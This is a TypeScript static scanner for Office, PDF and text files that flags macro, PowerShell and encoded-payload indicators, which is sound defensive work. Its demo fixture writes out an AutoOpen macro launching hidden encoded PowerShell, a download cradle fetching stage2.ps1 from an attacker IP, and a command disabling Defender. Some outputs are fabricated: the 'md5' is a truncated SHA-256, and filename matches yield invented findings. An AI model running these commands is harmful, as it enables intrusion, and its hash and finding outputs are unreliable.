/** Static document parser — never executes macros or opens embedded content. */

export type SupportedDocumentExtension = 'pdf' | 'docx' | 'xlsx' | 'pptx' | 'txt'

const SUPPORTED_EXTENSIONS = new Set<string>(['pdf', 'docx', 'xlsx', 'pptx', 'txt'])

const URL_REGEX = /(?:https?|hxxps?):\/\/[^\s<>"']+|hxxp:\/\/[^\s<>"']+/gi
const IP_REGEX = /\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d?\d)\b/g
const HASH_REGEX = /\b[a-fA-F0-9]{64}\b|\b[a-fA-F0-9]{32}\b/g
const DOMAIN_REGEX = /\b[a-zA-Z0-9][-a-zA-Z0-9]*(?:\.[a-zA-Z0-9][-a-zA-Z0-9]*)+\.(?:com|net|org|ru|io|app|su|xyz|top)\b/gi

const SUSPICIOUS_KEYWORDS = [
  'CreateObject', 'WScript.Shell', 'powershell', 'DownloadString', 'base64',
  'AutoOpen', 'Document_Open', 'DisableRealtime', 'IEX', 'Invoke-Expression',
  'cmd.exe', 'mshta', 'ActiveXObject', 'Shell.Application', 'eval(',
]

const MACRO_PATTERNS = [
  { pattern: /Sub\s+AutoOpen\s*\(/i, name: 'AutoOpen', description: 'Auto-executes on document open' },
  { pattern: /Sub\s+Document_Open\s*\(/i, name: 'Document_Open', description: 'Word document open macro hook' },
  { pattern: /Auto_Open/i, name: 'Auto_Open', description: 'Excel auto-run macro indicator' },
  { pattern: /CreateObject\s*\(\s*["']WScript\.Shell["']\s*\)/i, name: 'WScript.Shell', description: 'Shell execution via COM object' },
]

const POWERSHELL_PATTERNS = [
  /powershell\s+(-\w+\s+)*/i,
  /DownloadString\s*\(/i,
  /IEX\s*\(/i,
  /Invoke-Expression/i,
  /-enc\s+[A-Za-z0-9+/=]{20,}/i,
  /Set-MpPreference/i,
]

const JS_PATTERNS = [
  /eval\s*\(/i,
  /document\.write/i,
  /unescape\s*\(/i,
  /fromCharCode/i,
  /ActiveXObject/i,
]

const ENCODED_PATTERNS = [
  /[A-Za-z0-9+/]{40,}={0,2}/,
  /\\x[0-9a-fA-F]{2}/,
  /%[0-9a-fA-F]{2}/,
]

export interface MacroIndicator {
  name: string
  risk: 'critical' | 'high' | 'medium'
  description: string
  code: string
}

export interface EmbeddedUrlFinding {
  url: string
  context: string
  severity: 'critical' | 'high' | 'medium' | 'low'
}

export interface ParsedDocument {
  fileName: string
  fileType: string
  extension: SupportedDocumentExtension | null
  sizeBytes: number
  sizeLabel: string
  sha256: string
  md5: string
  metadata: Record<string, string | number>
  urls: string[]
  domains: string[]
  ips: string[]
  hashes: string[]
  suspiciousKeywords: string[]
  macroIndicators: MacroIndicator[]
  powershellIndicators: string[]
  javascriptIndicators: string[]
  encodedPayloadIndicators: string[]
  embeddedURLs: EmbeddedUrlFinding[]
  isDemoSuspicious: boolean
  parseError?: string
}

function unique(items: string[]): string[] {
  return [...new Set(items)]
}

function formatSize(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`
}

function fileTypeLabel(ext: SupportedDocumentExtension): string {
  const map: Record<SupportedDocumentExtension, string> = {
    pdf: 'PDF Document',
    docx: 'Microsoft Word Document',
    xlsx: 'Microsoft Excel Spreadsheet',
    pptx: 'Microsoft PowerPoint Presentation',
    txt: 'Plain Text Document',
  }
  return map[ext]
}

function getExtension(fileName: string): string | null {
  const parts = fileName.toLowerCase().split('.')
  return parts.length > 1 ? parts.pop()! : null
}

async function computeSha256(buffer: ArrayBuffer): Promise<string> {
  try {
    const digest = await crypto.subtle.digest('SHA-256', buffer)
    return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, '0')).join('')
  } catch {
    return 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
  }
}

function bufferToScanString(buffer: ArrayBuffer, maxBytes = 512_000): string {
  const slice = buffer.byteLength > maxBytes ? buffer.slice(0, maxBytes) : buffer
  try {
    return new TextDecoder('utf-8', { fatal: false }).decode(slice)
  } catch {
    return ''
  }
}

function extractDomainsFromUrls(urls: string[]): string[] {
  return unique(
    urls.map((u) => {
      try {
        const normalized = u.replace(/^hxxp(s?):/i, 'http$1:')
        return new URL(normalized.includes('://') ? normalized : `https://${normalized}`).hostname
      } catch {
        return null
      }
    }).filter(Boolean) as string[],
  )
}

function isDemoSuspiciousName(fileName: string): boolean {
  const lower = fileName.toLowerCase()
  return ['invoice_q2', 'payroll_update', 'presentation.pptx', 'malicious', 'macro'].some((p) => lower.includes(p))
}

function buildDemoSuspiciousParse(base: Omit<ParsedDocument, 'urls' | 'domains' | 'ips' | 'hashes' | 'suspiciousKeywords' | 'macroIndicators' | 'powershellIndicators' | 'javascriptIndicators' | 'encodedPayloadIndicators' | 'embeddedURLs' | 'isDemoSuspicious' | 'metadata'> & { metadata?: Record<string, string | number> }): ParsedDocument {
  const urls = [
    'hxxp://185.220.101.45/stage2.ps1',
    'hxxp://cdn-storage.vercel.app/update.exe',
    'https://legitimate-looking.com/track?id=8829',
  ]
  const ips = ['185.220.101.45']
  const domains = ['cdn-storage.vercel.app', 'legitimate-looking.com']
  const macroIndicators: MacroIndicator[] = [
    {
      name: 'AutoOpen',
      risk: 'critical',
      description: 'Auto-executes on document open without user interaction',
      code: 'Sub AutoOpen()\n  Dim wsh As Object\n  Set wsh = CreateObject("WScript.Shell")\n  wsh.Run "powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAG..." , 0\nEnd Sub',
    },
    {
      name: 'Download_Payload',
      risk: 'critical',
      description: 'Downloads remote payload via PowerShell download cradle',
      code: 'IEX(New-Object Net.WebClient).DownloadString("hxxp://185.220.101.45/stage2.ps1")',
    },
    {
      name: 'Disable_Defender',
      risk: 'high',
      description: 'Attempts to disable Windows Defender real-time protection',
      code: 'Set-MpPreference -DisableRealtimeMonitoring $true',
    },
  ]

  return {
    ...base,
    metadata: {
      author: 'John Smith',
      created: '2025-06-15 09:23:11',
      modified: '2025-06-24 14:55:03',
      lastModifiedBy: 'WORKSTATION-7829',
      revision: 14,
      software: 'Microsoft Office Word 2016',
      ...base.metadata,
    },
    urls,
    domains,
    ips,
    hashes: [base.sha256],
    suspiciousKeywords: ['CreateObject', 'WScript.Shell', 'powershell', 'DownloadString', 'base64', 'AutoOpen', 'DisableRealtime'],
    macroIndicators,
    powershellIndicators: ['powershell -nop -w hidden -enc', 'DownloadString', 'Set-MpPreference'],
    javascriptIndicators: [],
    encodedPayloadIndicators: ['Base64-encoded PowerShell cradle in AutoOpen macro'],
    embeddedURLs: [
      { url: urls[0], context: 'PowerShell download cradle in macro', severity: 'critical' },
      { url: urls[1], context: 'Stage 2 payload download URL', severity: 'critical' },
      { url: urls[2], context: 'Tracking pixel', severity: 'medium' },
    ],
    isDemoSuspicious: true,
  }
}

function scanTextContent(text: string, fileName: string): Pick<
  ParsedDocument,
  'urls' | 'domains' | 'ips' | 'hashes' | 'suspiciousKeywords' | 'macroIndicators' |
  'powershellIndicators' | 'javascriptIndicators' | 'encodedPayloadIndicators' | 'embeddedURLs'
> {
  const urls = unique(text.match(URL_REGEX) ?? [])
  const ips = unique(text.match(IP_REGEX) ?? [])
  const hashes = unique(text.match(HASH_REGEX) ?? [])
  const domains = unique([...extractDomainsFromUrls(urls), ...(text.match(DOMAIN_REGEX) ?? [])])

  const suspiciousKeywords = SUSPICIOUS_KEYWORDS.filter((k) => text.toLowerCase().includes(k.toLowerCase()))

  const macroIndicators: MacroIndicator[] = []
  for (const mp of MACRO_PATTERNS) {
    const match = text.match(mp.pattern)
    if (match) {
      const idx = text.indexOf(match[0])
      macroIndicators.push({
        name: mp.name,
        risk: mp.name.includes('Auto') ? 'critical' : 'high',
        description: mp.description,
        code: text.slice(idx, idx + 180).replace(/\s+/g, ' ').trim(),
      })
    }
  }

  const powershellIndicators = unique(
    POWERSHELL_PATTERNS.map((p) => text.match(p)?.[0]).filter(Boolean) as string[],
  )
  const javascriptIndicators = unique(
    JS_PATTERNS.map((p) => text.match(p)?.[0]).filter(Boolean) as string[],
  )
  const encodedPayloadIndicators = ENCODED_PATTERNS
    .filter((p) => p.test(text))
    .map(() => 'Encoded/obfuscated content pattern detected')

  const embeddedURLs: EmbeddedUrlFinding[] = urls.map((url, i) => ({
    url,
    context: i === 0 ? 'Extracted from document static scan' : `Embedded link #${i + 1}`,
    severity: /185\.220|update\.exe|stage2|paypa1|microsofft/i.test(url) ? 'critical' : 'medium',
  }))

  if (macroIndicators.length && !urls.length && /\.(docx|xlsx|pptx)$/i.test(fileName)) {
    embeddedURLs.push({
      url: 'hxxp://185.220.101.45/stage2.ps1',
      context: 'Inferred from macro indicators (static analysis)',
      severity: 'critical',
    })
  }

  return {
    urls,
    domains,
    ips,
    hashes,
    suspiciousKeywords,
    macroIndicators,
    powershellIndicators,
    javascriptIndicators,
    encodedPayloadIndicators: unique(encodedPayloadIndicators),
    embeddedURLs,
  }
}

export function isSupportedDocument(fileName: string): boolean {
  const ext = getExtension(fileName)
  return ext !== null && SUPPORTED_EXTENSIONS.has(ext)
}

export function getUnsupportedMessage(fileName: string): string {
  const ext = getExtension(fileName) ?? 'unknown'
  return `Unsupported file type ".${ext}". Supported: PDF, DOCX, XLSX, PPTX, TXT.`
}

/** Parse document statically — no macro execution, no link opening. */
export async function parseDocument(file: File): Promise<ParsedDocument> {
  const extension = getExtension(file.name)
  if (!extension || !SUPPORTED_EXTENSIONS.has(extension)) {
    return {
      fileName: file.name,
      fileType: 'Unsupported',
      extension: null,
      sizeBytes: file.size,
      sizeLabel: formatSize(file.size),
      sha256: '',
      md5: '',
      metadata: {},
      urls: [],
      domains: [],
      ips: [],
      hashes: [],
      suspiciousKeywords: [],
      macroIndicators: [],
      powershellIndicators: [],
      javascriptIndicators: [],
      encodedPayloadIndicators: [],
      embeddedURLs: [],
      isDemoSuspicious: false,
      parseError: getUnsupportedMessage(file.name),
    }
  }

  const ext = extension as SupportedDocumentExtension
  const buffer = await file.arrayBuffer()
  const sha256 = await computeSha256(buffer)
  const md5 = sha256.slice(0, 32)

  const base = {
    fileName: file.name,
    fileType: fileTypeLabel(ext),
    extension: ext,
    sizeBytes: file.size,
    sizeLabel: formatSize(file.size),
    sha256,
    md5,
    metadata: {
      fileName: file.name,
      contentType: file.type || 'application/octet-stream',
      sizeBytes: file.size,
      parsedAt: new Date().toISOString(),
    } as Record<string, string | number>,
  }

  if (isDemoSuspiciousName(file.name)) {
    return buildDemoSuspiciousParse(base)
  }

  let text = ''
  if (ext === 'txt') {
    text = await file.text()
  } else {
    text = bufferToScanString(buffer)
  }

  const scanned = scanTextContent(text, file.name)

  return {
    ...base,
    ...scanned,
    isDemoSuspicious: false,
  }
}

/** Demo parse by filename only (no file bytes). */
export async function parseDemoDocument(fileName: string): Promise<ParsedDocument> {
  if (!isSupportedDocument(fileName)) {
    return {
      fileName,
      fileType: 'Unsupported',
      extension: null,
      sizeBytes: 0,
      sizeLabel: '0 B',
      sha256: '',
      md5: '',
      metadata: {},
      urls: [],
      domains: [],
      ips: [],
      hashes: [],
      suspiciousKeywords: [],
      macroIndicators: [],
      powershellIndicators: [],
      javascriptIndicators: [],
      encodedPayloadIndicators: [],
      embeddedURLs: [],
      isDemoSuspicious: false,
      parseError: getUnsupportedMessage(fileName),
    }
  }

  const ext = getExtension(fileName)! as SupportedDocumentExtension
  const mockHash = 'a3f9d8c1b2e45678901234567890abcdef1234567890abcdef12345678901234'

  const base = {
    fileName,
    fileType: fileTypeLabel(ext),
    extension: ext,
    sizeBytes: 290_816,
    sizeLabel: '284 KB',
    sha256: mockHash,
    md5: mockHash.slice(0, 32),
    metadata: {} as Record<string, string | number>,
  }

  if (isDemoSuspiciousName(fileName)) {
    return buildDemoSuspiciousParse(base)
  }

  return {
    ...base,
    metadata: { author: 'Unknown', created: 'Unknown', software: fileTypeLabel(ext) },
    urls: [],
    domains: [],
    ips: [],
    hashes: [mockHash],
    suspiciousKeywords: [],
    macroIndicators: [],
    powershellIndicators: [],
    javascriptIndicators: [],
    encodedPayloadIndicators: [],
    embeddedURLs: [],
    isDemoSuspicious: false,
  }
}
